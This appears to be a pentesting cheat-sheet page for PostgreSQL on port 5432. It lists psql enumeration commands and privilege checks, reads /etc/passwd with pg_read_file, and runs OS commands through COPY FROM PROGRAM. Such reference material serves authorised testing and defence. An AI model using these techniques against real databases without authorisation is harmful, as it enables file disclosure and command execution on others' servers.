---
title: "5432 - PostgreSQL"
description: "Roles, database contents, server-file reads and COPY PROGRAM execution."
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  tags:
    visible: false
---

# 5432 - PostgreSQL

<p><i class="fa-database" style="color:blue;">:database:</i> <strong>5432/TCP</strong></p>

<details open>

<summary>Connect and enumerate</summary>

{% code title="Connect to an existing database" overflow="wrap" %}
```bash
TARGET=192.0.2.10
USER=analyst

psql "host=$TARGET port=5432 user=$USER dbname=postgres" -W
```
{% endcode %}

{% code title="List databases, roles and tables in psql" overflow="wrap" %}
```text
\conninfo
\l
\du
\c appdb
\dt *.*
```
{% endcode %}

{% code title="Check the SQL identity and server capabilities" overflow="wrap" %}
```sql
SELECT current_user, session_user;
SELECT rolname, rolsuper FROM pg_roles WHERE rolname = current_user;
SELECT pg_has_role(current_user, 'pg_read_server_files', 'MEMBER') AS file_read,
       pg_has_role(current_user, 'pg_execute_server_program', 'MEMBER') AS program_exec;
```
{% endcode %}

</details>

<details open>

<summary>Server-side file read</summary>

{% code title="Read a bounded part of a text file" overflow="wrap" %}
```sql
SELECT pg_read_file('/etc/passwd', 0, 4096);
```
{% endcode %}

Requires applicable function, path and OS permissions. Role inheritance, SET ROLE and superuser status affect effective access.

</details>

<details open>

<summary>Command execution</summary>

{% code title="Execute id and retrieve the output" overflow="wrap" %}
```sql
CREATE TEMP TABLE audit_exec(output text);
COPY audit_exec FROM PROGRAM 'id';
SELECT * FROM audit_exec;
DROP TABLE audit_exec;
```
{% endcode %}

Needs superuser or effective pg_execute_server_program rights and table permissions. The command runs as the database OS account.

</details>
